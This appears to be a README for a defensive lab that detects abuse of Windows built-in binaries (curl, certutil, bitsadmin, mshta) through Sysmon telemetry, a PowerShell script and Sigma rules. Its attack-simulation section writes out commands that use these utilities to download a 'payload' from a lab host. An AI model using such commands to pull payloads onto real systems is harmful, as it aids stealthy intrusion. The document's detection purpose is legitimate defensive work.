# Windows LOLBin Abuse Detection Lab

A hands-on endpoint detection project designed to simulate real-world SOC detection workflows using Sysmon telemetry and PowerShell-based detection logic.

The lab demonstrates how attackers can abuse legitimate Windows utilities (Living-off-the-Land Binaries) to download external payloads and how such behavior can be detected through command-line telemetry analysis.

---

## Overview

This project focuses on detecting suspicious use of Windows system binaries commonly abused by attackers, including:

- curl.exe
- certutil.exe
- bitsadmin.exe
- mshta.exe

These tools allow attackers to retrieve remote files without introducing new malware binaries, making them useful for evading traditional application control defenses.

The detection pipeline analyzes Sysmon Process Creation events and identifies suspicious command-line patterns indicative of payload retrieval activity.

---

## Key Features

- Endpoint telemetry monitoring using Sysmon
- Detection of Living-off-the-Land Binary abuse
- Command-line behavioral analysis
- Parent process validation
- Alert generation and logging
- Sigma rules mapped to MITRE ATT&CK
- SOC-style incident documentation

---

## Architecture

### Detection Pipeline

```mermaid
flowchart LR
    A[Attacker action<br/>LOLBin invoked] --> B[Sysmon<br/>Event ID 1]
    B --> C[Event log<br/>Sysmon/Operational]
    C --> D[PowerShell<br/>detection script]
    D --> E{Three conditions<br/>all met?}
    E -- no --> F[Discarded]
    E -- yes --> G[Alert raised<br/>console + log file]
    C --> H[Sigma rules<br/>portable to any SIEM]
```

The PowerShell script and the Sigma rules read the same telemetry from two different directions. The script is the working local implementation; the rules express the same logic in a vendor-neutral format that can be deployed to a SIEM.

## Lab Environment

The detection system was implemented in a virtual lab environment designed to simulate a basic endpoint monitoring workflow.

The lab consists of the following components:

- Windows 11 endpoint acting as the telemetry source
- Ubuntu HTTP server hosting test files used during attack simulation
- Host workstation used for investigation and script execution

The Windows endpoint runs Sysmon, which generates detailed process telemetry used by the detection script.

The detection has since also been validated on a live workstation running Sysmon with the SwiftOnSecurity configuration, against the full background process noise of a system in daily use rather than an isolated lab.

## Attack Simulation

To simulate adversarial behavior, a legitimate Windows binary was used to retrieve a file from a remote server.

This technique mimics how attackers abuse Living-off-the-Land Binaries (LOLBins) to download payloads without introducing external malware.

Example command used during testing:

```
curl.exe http://192.168.180.130/test.txt -o downloaded3.txt
```

Other LOLBins capable of similar activity include:

```
certutil.exe -urlcache -split -f http://192.168.180.130/test.txt payload.txt
bitsadmin /transfer job http://192.168.180.130/test.txt payload.txt
```

These commands demonstrate how legitimate system utilities can be abused to retrieve remote files.

## Telemetry Observed

The activity was captured using Sysmon Event ID 1 (Process Creation).

Key telemetry fields used during investigation include:

- Image
- ParentImage
- CommandLine
- User
- IntegrityLevel

Example observation from the Sysmon log:

```
Image:        C:\Windows\System32\curl.exe
ParentImage:  C:\Windows\System32\cmd.exe
CommandLine:  curl.exe http://192.168.180.130/test.txt -o downloaded3.txt
IntegrityLevel: Medium
```

These fields provide sufficient context to detect suspicious command-line behavior.

![Sysmon Event](screenshots/sysmon_event_curl.png)

## Detection Logic

The detection mechanism focuses on identifying suspicious command-line usage of known LOLBins.

The detection rule checks for the following conditions:

- Process name matches known LOLBins such as curl.exe, certutil.exe, bitsadmin.exe or mshta.exe
- CommandLine contains indicators of external resource retrieval
- Parent process is an interactive shell such as cmd.exe or powershell.exe
- Execution occurs under user context

When these conditions are met, the detection script generates a security alert.

**The parent process condition is what makes this rule usable in practice.** Every binary on the list is signed by Microsoft, ships with Windows and runs constantly on a healthy endpoint, so matching on the image name alone produces continuous noise — developer tooling and package managers call curl.exe routinely. What is genuinely unusual is a signed download-capable utility being launched by an interactive shell with a URL on the command line. Office applications are included in the parent list for the same reason: a document spawning a downloader is a delivery pattern, not ordinary use.

## Detection Script

The detection logic is implemented using a PowerShell script.

Script location: `detection-script/lolbin_detection.ps1`

The script performs the following operations:

- Reads Sysmon Process Creation events
- Parses event XML data
- Extracts relevant telemetry fields
- Applies detection conditions
- Generates a security alert
- Writes the alert to a persistent log file

Usage:

```powershell
.\lolbin_detection.ps1
.\lolbin_detection.ps1 -MaxEvents 5000 -Since (Get-Date).AddMinutes(-30)
```

Requires Sysmon installed and a session able to read the Sysmon operational log.

![Detection Script](screenshots/detection_script_alert.png)

## Alert Output

When suspicious activity is detected, an alert is generated and written to a log file.

Alert log location: `lolbin_alerts.log`

Example alert entry:

```
2026-03-05 21:14:22 ALERT: Suspicious LOLBin download detected
Process: curl.exe
Parent: cmd.exe
CommandLine: curl.exe http://192.168.180.130/test.txt -o downloaded3.txt
```

![Alert Log](screenshots/alert_log.png)

This allows analysts to quickly identify suspicious command execution.

## Sigma Detection Rules

The same logic is expressed as Sigma rules in [`detections/`](detections/), so it can be deployed to a SIEM rather than run locally.

| Rule | Binary | ATT&CK technique |
|---|---|---|
| [Certutil downloading a remote file from an interactive shell](detections/certutil_download_from_interactive_shell.yml) | certutil.exe | T1105 Ingress Tool Transfer, T1218.010 Regsvr32 / signed binary proxy |
| [Bitsadmin transferring a remote file](detections/bitsadmin_transfer_remote_file.yml) | bitsadmin.exe | T1105 Ingress Tool Transfer, T1197 BITS Jobs |
| [Curl downloading a remote file to disk from an interactive shell](detections/curl_download_from_interactive_shell.yml) | curl.exe | T1105 Ingress Tool Transfer |
| [Mshta executing a remotely hosted payload](detections/mshta_executing_remote_payload.yml) | mshta.exe | T1218.005 Mshta |

The first three cover retrieval. The mshta rule covers execution instead — a hit there means the payload is already running, not merely staged, which is why it is scored and triaged differently.

Public Sigma rules exist for several of these binaries. The rules here narrow them with the interactive-parent condition observed in this lab, which is what keeps the false positive rate workable on an endpoint in daily use.

## MITRE ATT&CK Mapping

The observed activity corresponds to the following MITRE ATT&CK techniques:

- **T1105** — Ingress Tool Transfer
- **T1218** — Signed Binary Proxy Execution (subtechniques .005 Mshta, .010 Regsvr32)
- **T1197** — BITS Jobs

These techniques describe how attackers abuse legitimate Windows binaries to retrieve external payloads and to execute them under a trusted process.

## Limitations

This project demonstrates a proof-of-concept detection pipeline and includes several limitations:

- Detection relies only on process creation telemetry
- Network-level telemetry is not analyzed
- The detection script processes local logs rather than centralized SIEM data
- Behavioral baselining is not implemented

Despite these limitations, the project demonstrates how command-line telemetry can be leveraged for effective threat detection.

## Repository Structure

```
windows-lolbin-detection-lab/
├── detection-script/
│   └── lolbin_detection.ps1
├── detections/
│   ├── certutil_download_from_interactive_shell.yml
│   ├── bitsadmin_transfer_remote_file.yml
│   ├── curl_download_from_interactive_shell.yml
│   └── mshta_executing_remote_payload.yml
├── incident-report/
│   └── lolbin_detection_case.md
├── screenshots/
│   ├── sysmon_event_curl.png
│   ├── detection_script_alert.png
│   └── alert_log.png
├── .gitignore
└── README.md
```

## Related Work

- [SOC Honeypot Lab](https://github.com/MiecznikH/soc-honeypot-lab) — live SSH honeypots feeding a Wazuh SIEM, with five threat analyses and Sigma rules written from captured traffic
